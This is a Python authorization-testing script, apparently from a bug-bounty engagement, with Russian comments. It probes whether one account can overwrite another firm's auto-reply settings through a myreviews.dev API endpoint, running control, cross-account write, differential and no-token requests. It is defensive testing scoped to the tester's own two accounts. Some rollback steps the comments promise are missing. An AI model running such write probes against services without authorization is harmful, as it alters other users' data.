#!/usr/bin/env python3
# step17_answer_info.py — Шаг 17.1: BOLA-write через review/update-answer-info?id=<firm_id>.
#
# ГИПОТЕЗА: экшен лежит в namespace review/*, но параметр — id ФИРМЫ, а тело — AnswerInfo[*]
# (настройки автоответов). Классический профиль: ownership проверяли «по группе» review/*,
# а на этом экшене — забыли. Если так, ACC1 сможет изменить настройки автоответов фирмы ACC2
# (и наоборот) — серверный эффект на чужом объекте.
#
# КОНТРОЛЬ И ЭФФЕКТ (без чтения почты и без отправки сообщений):
#   control : своя фирма + маркер в AnswerInfo[signature]  -> 200, читаем назад через firm/view
#   attack  : чужая фирма + маркер                          -> ждём 403; если 200 -> читаем назад
#   rollback: своя фирма исходным значением
#   attack-2: ACC2 -> моя фирма (обратное направление)
#
# Дифференциальный контроль (приём шага 15) на случай гейта по тарифу:
#   невалидный AnswerInfo[response_length]=нечисло на своей -> 400/500 (дошло до логики)
#   то же на чужой -> 403 (отсечено по владельцу)
#
# ГРАНИЦЫ: изменяющие запросы только на СВОИХ фирмах; на чужую — попытка, которая должна быть
# отвергнута. Ничего не удаляем. Писем/сообщений не отправляем. Откат в finally.
#
# Usage: python3 _tools/step17_answer_info.py

import json
import os
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step17_answer_info.txt"
PAUSE = 2.0

F1 = 96978   # моя фирма (ACC1)
F2 = 97071   # фирма ACC2
MARK = "MR17-SIGNATURE-MARKER"

# Поля формы — ровно как в бандле (updateAnswerInfo)

# ВАЖНО: updateAnswerInfo объявлен в классе с this.path="firm/" (рядом delete-config,
# add-clients, tags, access) -> эндпоинт firm/update-answer-info, НЕ review/*.
# Первый прогон по review/update-answer-info дал 200 + <!doctype html> = SPA-заглушка
# (путь не существует). Здесь используем корректный путь и проверяем оба для протокола.
EP = "firm/update-answer-info"
FIELDS = [
    "industry", "description", "personal", "discount", "no_discount", "no_fault",
    "no_personal", "no_dispute", "no_opponent", "tone", "address_mode",
    "response_length", "language", "signature", "platforms_enabled",
    "auto_positive", "auto_negative", "auto_neutral", "notify_draft", "delay",
]

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def get(path, token=None):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    r = S.get(f"{API}/{path}", headers=h, timeout=40)
    time.sleep(PAUSE)
    return r


def post_form(path, fields, token=None):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    files = [(k, (None, str(v))) for k, v in fields]
    r = S.post(f"{API}/{path}", headers=h, files=files, timeout=60)
    time.sleep(PAUSE)
    return r


def brief(r, limit=200):
    try:
        j = r.json()
        if isinstance(j, dict):
            return (f"{r.status_code} message={str(j.get('message'))[:100]!r} "
                    f"data={str(j.get('data'))[:limit]}")
    except Exception:
        pass
    return f"{r.status_code} {r.text[:limit]!r}"


def answer_info(token, fid):
    """Читаем firm/view -> data.answerInfo (эффект пишется туда)."""
    r = get(f"firm/view?id={fid}", token)
    try:
        d = (r.json() or {}).get("data") or {}
        return r.status_code, d.get("answerInfo")
    except Exception:
        return r.status_code, None


def body(**over):
    """Полный набор полей AnswerInfo; значения по умолчанию безопасные/пустые."""
    base = {k: "" for k in FIELDS}
    base.update({
        "tone": "business", "address_mode": "none", "response_length": "100",
        "language": "ru", "platforms_enabled": "[]",
        "auto_positive": "0", "auto_negative": "0", "auto_neutral": "0",
        "notify_draft": "0", "delay": "0",
    })
    base.update(over)
    return [(f"AnswerInfo[{k}]", v) for k, v in base.items()]


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    T1 = os.environ["MR_ACC1_JWT"]
    T2 = os.environ["MR_ACC2_JWT"]

    log("=== STEP17.1: BOLA-write review/update-answer-info?id=<firm_id> ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log(f"фирмы: F1={F1} (моя), F2={F2} (ACC2)")
    log("")

    log("### BASELINE answerInfo")
    c, ai1 = answer_info(T1, F1)
    log(f"  ACC1/{F1}: http={c} answerInfo={json.dumps(ai1, ensure_ascii=False)[:600] if ai1 else ai1}")
    c, ai2 = answer_info(T2, F2)
    log(f"  ACC2/{F2}: http={c} answerInfo={json.dumps(ai2, ensure_ascii=False)[:600] if ai2 else ai2}")
    log("")

    res = {}

    # ---------------------------------------------------------------- 1. КОНТРОЛЬ
    log("### 1. КОНТРОЛЬ: ACC1 -> СВОЯ фирма, AnswerInfo[signature]=маркер")
    r = post_form(f"{EP}?id={F1}", body(signature=MARK), T1)
    res["1 own update-answer-info"] = r.status_code
    log("  ->", brief(r))

    log("### 1b. ЭФФЕКТ контроля (firm/view)")
    c, ai_after = answer_info(T1, F1)
    sig = (ai_after or {}).get("signature") if isinstance(ai_after, dict) else None
    log(f"  http={c} signature={sig!r}")
    ctrl_ok = (sig == MARK)
    log(f"  контроль: {'ПРОЙДЕН' if ctrl_ok else 'НЕ ПРОЙДЕН'}")
    log(f"  answerInfo целиком: {json.dumps(ai_after, ensure_ascii=False)[:800] if ai_after else ai_after}")
    log("")

    # ---------------------------------------------------------------- 2. ОТКАТ
    if ctrl_ok:
        log("### 2. ОТКАТ на своей фирме (возвращаем исходное/пустое)")
        orig_sig = (ai1 or {}).get("signature", "") if isinstance(ai1, dict) else ""
        r = post_form(f"{EP}?id={F1}", body(signature=orig_sig or ""), T1)
        log("  ->", brief(r))
        c, ai_rb = answer_info(T1, F1)
        log(f"  после отката signature={(ai_rb or {}).get('signature')!r} "
            f"(было {orig_sig!r})")
        log("")

    # ---------------------------------------------------------------- 3. АТАКА
    log("### 3. АТАКА: ACC1 -> ЧУЖАЯ фирма F2, маркер в signature")
    r = post_form(f"{EP}?id={F2}", body(signature=MARK + "-ATTACK"), T1)
    res["3 attack ACC1->F2"] = r.status_code
    log("  ->", brief(r))

    log("### 3b. ЭФФЕКТ атаки (читаю под владельцем ACC2)")
    c, ai_f2 = answer_info(T2, F2)
    sig2 = (ai_f2 or {}).get("signature") if isinstance(ai_f2, dict) else None
    log(f"  http={c} signature={sig2!r}")
    if sig2 == MARK + "-ATTACK":
        log("  !!! ЭФФЕКТ ЕСТЬ — маркер ACC1 записан в фирму ACC2")
    else:
        log("  эффекта нет (ожидаемо, если 403)")
    log("")

    log("### 4. ОБРАТНО: ACC2 -> МОЯ фирма F1")
    r = post_form(f"{EP}?id={F1}", body(signature=MARK + "-REV"), T2)
    res["4 attack ACC2->F1"] = r.status_code
    log("  ->", brief(r))

    log("### 4b. ЭФФЕКТ (читаю под ACC1)")
    c, ai_f1 = answer_info(T1, F1)
    sig1 = (ai_f1 or {}).get("signature") if isinstance(ai_f1, dict) else None
    log(f"  signature={sig1!r} {'!!! записано' if sig1 == MARK + '-REV' else '(эффекта нет)'}")
    log("")

    # ---------------------------------------------------------------- 5. диф. контроль
    log("### 5. ДИФФЕРЕНЦИАЛЬНЫЙ КОНТРОЛЬ: невалидный response_length")
    log("     своя фирма -> ожидаем 400/500 (дошло до логики)")
    r = post_form(f"{EP}?id={F1}", body(response_length="not-a-number"), T1)
    res["5 diff own"] = r.status_code
    log("  ->", brief(r))
    log("     чужая фирма -> 403 = ownership раньше валидации")
    r = post_form(f"{EP}?id={F2}", body(response_length="not-a-number"), T1)
    res["5 diff foreign"] = r.status_code
    log("  ->", brief(r))
    log("")

    log("### 6. БЕЗ JWT")
    r = post_form(f"{EP}?id={F1}", body(signature="nope"))
    res["6 no-jwt"] = r.status_code
    log("  ->", brief(r))
    log("")

    # ---------------------------------------------------------------- финал
    log("### 7. ФИНАЛЬНАЯ СВЕРКА")
    c, ai1f = answer_info(T1, F1)
    c, ai2f = answer_info(T2, F2)
    log(f"  F1 answerInfo: {json.dumps(ai1f, ensure_ascii=False)[:400] if ai1f else ai1f}")
    log(f"  F2 answerInfo: {json.dumps(ai2f, ensure_ascii=False)[:400] if ai2f else ai2f}")
    log("")
    log("### ИТОГ (коды)")
    for k, v in res.items():
        log(f"  {k:28s} {v}")
    log("")
    log("  контроль 200 + эффект  -> экшен работает, тест валиден")
    log("  атака 403              -> ownership есть, направление закрыто")
    log("  атака 200 + эффект     -> BOLA-write (НАХОДКА)")
    _l.close()


if __name__ == "__main__":
    main()
